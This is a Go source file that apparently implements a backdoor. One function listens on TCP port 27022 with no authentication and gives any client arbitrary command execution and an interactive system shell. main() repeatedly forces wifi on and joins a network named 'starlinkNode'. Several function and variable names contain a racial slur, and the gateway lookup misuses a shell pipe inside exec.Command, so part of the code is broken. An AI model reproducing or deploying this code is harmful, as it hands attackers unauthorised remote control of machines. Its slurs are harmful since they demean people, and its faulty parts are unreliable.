package main

import (
	"bufio"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"
)

func fuga() {
	ln, err := net.Listen("tcp", ":27022")
	check(err)
	println("listening on port 27022")
	for {
		conn, err := ln.Accept()
		if err != nil {
			println(err)
			continue
		}
		go handleConnection(conn)
	}
}

// shout out for @meatballsmogger for his meatproxy abilities big guy big Time
func getSystemDefaultShell() string {
	shell := os.Getenv("SHELL")
	if shell == "" && runtime.GOOS == "linux" {
		return "/bin/bash"
	}
	if shell == "" && runtime.GOOS == "darwin" {
		return "/bin/bash"
	}
	if runtime.GOOS == "windows" {
		return "cmd.exe"
	}
	return "/bin/sh"
}
func check(e error) {
	if e != nil {
		panic(e)

	}
}
func writetothisnigga(thenigga net.Conn, whatweactuallywanttowritetothenigga io.ReadCloser) {
	buf := make([]byte, 1024)
	for {
		n, err := whatweactuallywanttowritetothenigga.Read(buf)
		if n > 0 {
			thenigga.Write(buf[:n])
		} else if err != nil {
			if err == io.EOF {
				return
			}
		}

	}
}
func println(s any) {
	fmt.Println(s)
}

func handleConnection(conn net.Conn) {

	defer conn.Close()
	reader := bufio.NewReader(conn)
	conn.Write([]byte("greetings\n"))
	for {
		input, err := reader.ReadString('\n')
		if err != nil {
			if input == "" {
				conn.Write([]byte("\n"))

			}
		} else {
			words := strings.Fields(strings.TrimSuffix(input, "\n"))
			println(words)
			if len(words) == 0 {
				//who wrote this why we writin " "??
				if err != nil {
					conn.Write([]byte(" "))
				}
				continue
			}

			switch strings.ToLower(words[0]) {
			case "cmd":
				if len(words) < 1 {
					fmt.Println("huh")

				} else {
					cmd := exec.Command(words[1], words[2:]...)

					out, err := cmd.StdoutPipe()
					check(err)

					err = cmd.Start()
					if err != nil {
						println(err)
					}
					buff := make([]byte, 1024)
					for {
						n, err := out.Read(buff)
						if n > 0 {
							conn.Write(buff[:n])
						}
						if err == io.EOF {
							break
						}
						if err != nil {
							check(err)
						}
					}
					cmd.Wait()
				}

			case "quit":
				conn.Write([]byte("end"))
				conn.Close()
			case "shell":
				cmd := exec.Command(getSystemDefaultShell())
				in, err := cmd.StdinPipe()
				if err == nil {
					out, err := cmd.StdoutPipe()
					if err == nil {
						er, err := cmd.StderrPipe()
						if err == nil {
							err = cmd.Start()
							if err == nil {
								go writetothisnigga(conn, out)
								go writetothisnigga(conn, er)

								//host, err := os.Hostname()
								if err != nil {
									//host = "lolcantgethost"
								}
								// junk ?
								//wd, err := os.Getwd()
								//if err != nil {
								//wd = "cantgetwd?"
								//
								//buf := bufio.NewReader(conn)						}
								for {
									//conn.Write([]byte("\n" + host + " $ "))
									_, err = io.Copy(in, conn)
									if err != nil {
										break
									}
								}
							} else {
								conn.Write([]byte("well i cant start the command\n" + err.Error()))
							}
						} else {
							conn.Write([]byte("cant open error pipe\n" + err.Error()))
						}

					} else {
						conn.Write([]byte("cant open output pipe\n" + err.Error()))
					}

				} else {
					conn.Write([]byte("cant open input pipe\n" + err.Error()))
				}

			case "ssX11":
				//this gonna take a lot chatgpt said
			case "sswin":

			default:
				conn.Write([]byte("unknown cmd\n"))
			}

		}

	}

}
func main() {
	for {
		time.Sleep(5 * time.Second)
		if runtime.GOOS == "windows" {
			continue
		}

		onwifi := exec.Command("nmcli", "-t", "-f", "TYPE,STATE", "device")
		onwifiout, err := onwifi.Output()
		if err != nil {
			println(err)
		}
		lines := strings.SplitSeq(string(onwifiout), "\n")
		for line := range lines {
			if strings.Contains(line, "wifi:unavailable") {
				nmcli := exec.Command(
					"nmcli",
					"radio",
					"wifi",
					"on")
				out, err := nmcli.Output()
				if err != nil {
					println(err)
					continue
				}
				fmt.Println("out : " + string(out))
				nmcli.Wait()
				continue
			}
			if strings.Contains(line, "wifi:disconnected") {
				cmd := exec.Command(
					"nmcli",
					"device",
					"wifi",
					"list")
				out, err := cmd.Output()
				if err != nil {
					println(err)
					continue
				}
				list := string(out)
				//fmt.Println("out : " + list)
				cmd.Wait()

				if list != "" && strings.Contains(list, "starlinkNode") {
					connect := exec.Command(
						"nmcli",
						"device",
						"wifi",
						"connect",
						"starlinkNode")
					connected, err := connect.Output()
					if err != nil {
						println(err)
						continue
					}
					if strings.Contains(string(connected), "successfully activated") {
						gateway := exec.Command("ip", "route", "|", "grep", "default")
						output, err := gateway.Output()
						if err != nil {
							println(err)
							continue
						}
						var gatewayIP string
						words := strings.Split(string(output), " ")
						for n, word := range words {
							if word == "via" {
								gatewayIP = words[n+1]
							}
						}
						if gatewayIP == "" {
							fmt.Println("could not find gateway ip")
							continue
						}

					}
					if strings.Contains(line, "wifi:connected") {

					}
				}

			}
		}
	}
}
